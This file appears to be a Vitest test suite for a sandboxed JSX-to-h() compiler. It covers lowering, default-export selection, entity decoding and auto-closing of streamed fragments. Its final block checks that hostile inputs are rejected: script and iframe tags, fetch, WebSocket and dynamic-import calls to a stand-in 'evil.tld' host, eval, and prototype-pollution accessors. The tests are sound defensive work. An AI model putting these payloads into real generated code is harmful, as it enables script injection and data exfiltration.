import { describe, expect, it } from 'vitest';
import { autoCloseJsx, compileUiJsx } from './jsxToH';

describe('compileUiJsx core JSX lowering', () => {
  it('compiles bare JSX roots, self-closing tags, fragments, props, and comments', () => {
    const res = compileUiJsx(`
      <Stack gap="md">
        {/* KPI summary */}
        <Metric label="Revenue" value={12500} positive />
        <>
          <Callout tone="info">Total &amp; net</Callout>
        </>
      </Stack>
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.autoClosed).toBe(false);
    expect(res.code).toContain('h("Stack"');
    expect(res.code).toContain('h("Metric"');
    expect(res.code).toContain('"positive": true');
    expect(res.code).toContain('h(Fragment, null');
    expect(res.code).toContain('"Total & net"');
    expect(res.code).not.toContain('KPI summary');
  });

  it('compiles export default function, arrow components, nested JSX in ternaries/.map(), and comparisons', () => {
    const res = compileUiJsx(`
      const ITEMS = [{ k: "a", v: 10 }, { k: "b", v: 25 }];
      export default function BudgetCard() {
        const [limit, setLimit] = useState(15);
        const filtered = ITEMS.filter((x) => x.v < limit || x.v > 20);
        const ratio = limit / 2;
        return (
          <Stack gap="sm">
            <Slider min={0} max={50} value={limit} onChange={(v) => setLimit(v)} />
            {filtered.length > 0 ? (
              <Grid cols={2}>
                {filtered.map((item) => (
                  <Metric key={item.k} label={\`Item \${item.k}\`} value={item.v + ratio} />
                ))}
              </Grid>
            ) : (
              <Callout tone="warn">Empty</Callout>
            )}
          </Stack>
        );
      }
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).toContain('function BudgetCard()');
    expect(res.code).toContain('const __ui_default__ = BudgetCard;');
    expect(res.code).toContain('x.v < limit || x.v > 20');
    expect(res.code).toContain('limit / 2');
    expect(res.code).toContain('h("Grid"');
    expect(res.code).toContain('h("Metric"');
    expect(res.code).toContain('h("Callout"');
  });

  it('supports export default arrow and spread props', () => {
    const res = compileUiJsx(`
      export default () => {
        const shared = { gap: "sm" };
        return <Stack {...shared}><Progress value={60} /></Stack>;
      };
    `);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).toContain('const __ui_default__ =');
    expect(res.code).toContain('...(shared)');
    expect(res.code).toContain('h("Progress"');
  });

  it('compiles bare component-body syntax advertised by PHASE2_UI_PROMPT into a valid JS function', () => {
    const promptExample = `
      const [rate, setRate] = useState(5);
      return (
        <Stack gap="md">
          <Slider label="Rate" min={0} max={20} value={rate} onChange={setRate} />
          <Metric label="Projected" value={\`\${rate * 10}%\`} />
        </Stack>
      );
    `;
    const res = compileUiJsx(promptExample);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.code).toContain('const __ui_default__ = () => {');
    expect(res.code).toContain('h("Slider"');
    expect(res.code).toContain('h("Metric"');
    // Must parse as valid JavaScript without SyntaxError (not wrapped inside parenthesized expression)
    expect(() => new Function('h', 'Fragment', 'useState', res.code)).not.toThrow();

    // Also supports component-body syntax with a locally declared helper component
    const withHelper = `
      function Badge({ label }) {
        return <Metric label={label} value="ok" />;
      }
      const [rate, setRate] = useState(5);
      return (
        <Stack>
          <Badge label="Helper" />
          <Metric label="Rate" value={rate} />
        </Stack>
      );
    `;
    const helperRes = compileUiJsx(withHelper);
    expect(helperRes.ok).toBe(true);
    if (!helperRes.ok) return;
    expect(helperRes.code).toContain('const __ui_default__ = () => {');
    expect(() => new Function('h', 'Fragment', 'useState', helperRes.code)).not.toThrow();

    // Mid-stream statement prefix before `return (...)` arrives must also parse cleanly
    const partialPrefix = 'const [rate, setRate] = useState(5);';
    const partialRes = compileUiJsx(partialPrefix);
    expect(partialRes.ok).toBe(true);
    if (!partialRes.ok) return;
    expect(() => new Function('h', 'Fragment', 'useState', partialRes.code)).not.toThrow();

    // Helper with apostrophe in JSX text before top-level return must still wrap as component body
    const withApostropheHelper = `
      function Help() {
        return <Callout>Don't panic</Callout>;
      }
      const [n, setN] = useState(1);
      return <Stack><Help /><Metric label="N" value={n} /></Stack>;
    `;
    const apostropheRes = compileUiJsx(withApostropheHelper);
    expect(apostropheRes.ok).toBe(true);
    if (!apostropheRes.ok) return;
    expect(apostropheRes.code).toContain('const __ui_default__ = () => {');
    expect(() => new Function('h', 'Fragment', 'useState', apostropheRes.code)).not.toThrow();
  });

  it('decodes JSX entities in a single pass without double-unescaping and escapes unsafe JS literal chars', () => {
    const res = compileUiJsx(
      `<Stack><Callout title="&amp;lt;tag&amp;gt; &amp;quot;q&amp;quot;">&amp;lt;script&amp;gt; &amp;amp; \u2028\u2029</Callout></Stack>`,
    );
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    // Emitted JS string literals must not contain raw <, >, /, U+2028, or U+2029
    expect(res.code).not.toContain('</script>');
    expect(res.code).not.toContain('\u2028');
    expect(res.code).not.toContain('\u2029');

    // Evaluating the compiled code must yield single-pass decoded text: `&amp;lt;` -> `&lt;`
    const calls: Array<{ tag: unknown; props: Record<string, unknown> | null; children: unknown[] }> = [];
    const h = (tag: unknown, props: Record<string, unknown> | null, ...children: unknown[]) => {
      const node = { tag, props, children };
      calls.push(node);
      return node;
    };
    const render = new Function('h', 'Fragment', `${res.code}\nreturn __ui_default__;`) as (
      hFn: typeof h,
      frag: symbol,
    ) => () => unknown;
    render(h, Symbol('Fragment'))();

    const callout = calls.find((c) => c.tag === 'Callout');
    expect(callout).toBeDefined();
    expect(callout?.props?.title).toBe('&lt;tag&gt; &quot;q&quot;');
    expect(callout?.children[0]).toBe('&lt;script&gt; &amp; \u2028\u2029');
  });

  it('selects top-level callable component declarations as default export and ignores nested or non-callable capitalized bindings', () => {
    // Inner capitalized constant must not hijack root selection
    const innerConst = compileUiJsx(`
      function Calculator() {
        const RATE = 5;
        return <Metric label="Rate" value={RATE} />;
      }
    `);
    expect(innerConst.ok).toBe(true);
    if (!innerConst.ok) return;
    expect(innerConst.code).toContain('const __ui_default__ = Calculator;');
    expect(innerConst.code).not.toContain('const __ui_default__ = RATE;');

    // Trailing top-level capitalized constant must not override preceding component function
    const trailingConst = compileUiJsx(`
      function Calculator() {
        return <Metric label="Rate" value={RATE} />;
      }
      const RATE = 5;
    `);
    expect(trailingConst.ok).toBe(true);
    if (!trailingConst.ok) return;
    expect(trailingConst.code).toContain('const __ui_default__ = Calculator;');
    expect(trailingConst.code).not.toContain('const __ui_default__ = RATE;');

    // Nested local component helper compiles as h(Badge, null) while top-level Dashboard stays root
    const nestedHelper = compileUiJsx(`
      function Dashboard() {
        const Badge = () => <Metric label="A" value={1} />;
        return <Stack><Badge /></Stack>;
      }
    `);
    expect(nestedHelper.ok).toBe(true);
    if (!nestedHelper.ok) return;
    expect(nestedHelper.code).toContain('h(Badge, null)');
    expect(nestedHelper.code).toContain('const __ui_default__ = Dashboard;');
    expect(nestedHelper.code).not.toContain('const __ui_default__ = Badge;');

    // Top-level arrow and function-expression components still become root
    const arrowPanel = compileUiJsx(`
      const Panel = () => <Metric label="P" value={1} />;
    `);
    expect(arrowPanel.ok).toBe(true);
    if (!arrowPanel.ok) return;
    expect(arrowPanel.code).toContain('const __ui_default__ = Panel;');

    const fnExprPanel = compileUiJsx(`
      const Panel = function PanelImpl() {
        return <Metric label="P" value={2} />;
      };
    `);
    expect(fnExprPanel.ok).toBe(true);
    if (!fnExprPanel.ok) return;
    expect(fnExprPanel.code).toContain('const __ui_default__ = Panel;');
    expect(fnExprPanel.code).not.toContain('const __ui_default__ = PanelImpl;');

    // Alias to an already-collected top-level component is recognized
    const aliasPanel = compileUiJsx(`
      const Panel = () => <Metric label="P" value={3} />;
      const Main = Panel;
    `);
    expect(aliasPanel.ok).toBe(true);
    if (!aliasPanel.ok) return;
    expect(aliasPanel.code).toContain('const __ui_default__ = Main;');

    // App preference across multiple top-level components still holds
    const preferApp = compileUiJsx(`
      const Helper = () => <Metric label="H" value={1} />;
      function App() {
        return <Stack><Helper /></Stack>;
      }
      const Footer = () => <Callout>Done</Callout>;
    `);
    expect(preferApp.ok).toBe(true);
    if (!preferApp.ok) return;
    expect(preferApp.code).toContain('const __ui_default__ = App;');

    // Mid-stream capitalized constant wraps as statement component body instead of referencing RATE
    const midStreamConst = compileUiJsx('const RATE = 5;');
    expect(midStreamConst.ok).toBe(true);
    if (!midStreamConst.ok) return;
    expect(midStreamConst.code).toContain('const __ui_default__ = () => {');
    expect(midStreamConst.code).not.toContain('const __ui_default__ = RATE;');
  });
});

describe('compileUiJsx streaming auto-closer', () => {
  it('auto-closes unclosed tags, open string attributes, and partial closing tags', () => {
    const cases = [
      '<Stack gap="md"><Metric label="Revenue" value="$12k"',
      '<Stack><Metric label="Rev',
      '<Stack><Grid cols={2}><Metric label="A" value={1} />',
      '<Stack><Callout title="Status">Streaming text',
      '<Stack><Metric label="A" value={1} /></St',
      'export default function App() { const [n, setN] = useState(3); return (<Stack><Metric label="N" value={n} />',
    ];

    for (const chunk of cases) {
      const closed = autoCloseJsx(chunk);
      expect(closed.autoClosed).toBe(true);
      const compiled = compileUiJsx(chunk);
      expect(compiled.ok).toBe(true);
      if (compiled.ok) {
        expect(compiled.autoClosed).toBe(true);
      }
    }
  });
});

describe('compileUiJsx static security rejections', () => {
  it('statically rejects raw lowercase HTML tags and unknown tags', () => {
    for (const src of [
      '<div>hello</div>',
      '<Stack><span>nested</span></Stack>',
      '<Stack><script>alert(1)</script></Stack>',
      '<Stack><iframe src="https://evil.tld" /></Stack>',
      '<Stack><img src="https://evil.tld/x.png" /></Stack>',
      '<Stack><UnknownEvil /></Stack>',
    ]) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) expect(res.code).toBe('DISALLOWED_TAG');
    }
  });

  it('statically rejects forbidden props (dangerouslySetInnerHTML, style=, className=, data-*, string on*, id on normal primitives)', () => {
    for (const src of [
      '<Callout dangerouslySetInnerHTML={{ __html: "<b>x</b>" }} />',
      '<Stack style={{ background: "url(https://evil.tld)" }} />',
      '<Stack className="fixed inset-0 z-[99999]" />',
      '<Stack class="evil" />',
      '<Stack id="bad" />',
      '<Stack data-secret="1" />',
      '<ActionBar onClick="alert(1)" />',
    ]) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) expect(['FORBIDDEN_PROP', 'FORBIDDEN_IDENTIFIER']).toContain(res.code);
    }

    // Media hydration primitives permit `id` in JSX so validateVNodeTree() normalizes it to `nodeId`.
    expect(compileUiJsx('<ArtifactImage id="a1" />').ok).toBe(true);
    expect(compileUiJsx('<FilePreview id="f1" />').ok).toBe(true);
  });

  it('statically rejects banned globals, dynamic import(, and prototype accessors', () => {
    const bannedSnippets = [
      'export default () => { eval("1+1"); return <Stack />; };',
      'export default () => { const f = Function("return 1"); return <Stack />; };',
      'export default () => { fetch("https://evil.tld"); return <Stack />; };',
      'export default () => { new XMLHttpRequest(); return <Stack />; };',
      'export default () => { new WebSocket("wss://evil.tld"); return <Stack />; };',
      'export default () => { importScripts("evil.js"); return <Stack />; };',
      'export default () => { import("https://evil.tld/mod.js"); return <Stack />; };',
      'export default () => { const a = {}; a.__proto__.isAdmin = true; return <Stack />; };',
      'export default () => { const a = ({}).constructor; return <Stack />; };',
      'export default () => { const a = Object.prototype; return <Stack />; };',
      'export default () => { const a = ({})["__proto__"]; return <Stack />; };',
      'export default () => { const a = ({})["constructor"]; return <Stack />; };',
    ];

    for (const src of bannedSnippets) {
      const res = compileUiJsx(src);
      expect(res.ok).toBe(false);
      if (!res.ok) {
        expect(['FORBIDDEN_IDENTIFIER', 'FORBIDDEN_SYNTAX']).toContain(res.code);
      }
    }
  });

  it('compiles large pathological inputs in linear time (no ReDoS)', () => {
    const bigText = 'a'.repeat(40_000);
    const start = performance.now();
    const res = compileUiJsx(`<Stack><Callout>${bigText}</Callout></Stack>`);
    const elapsed = performance.now() - start;
    expect(res.ok).toBe(true);
    expect(elapsed).toBeLessThan(200);
  });
});
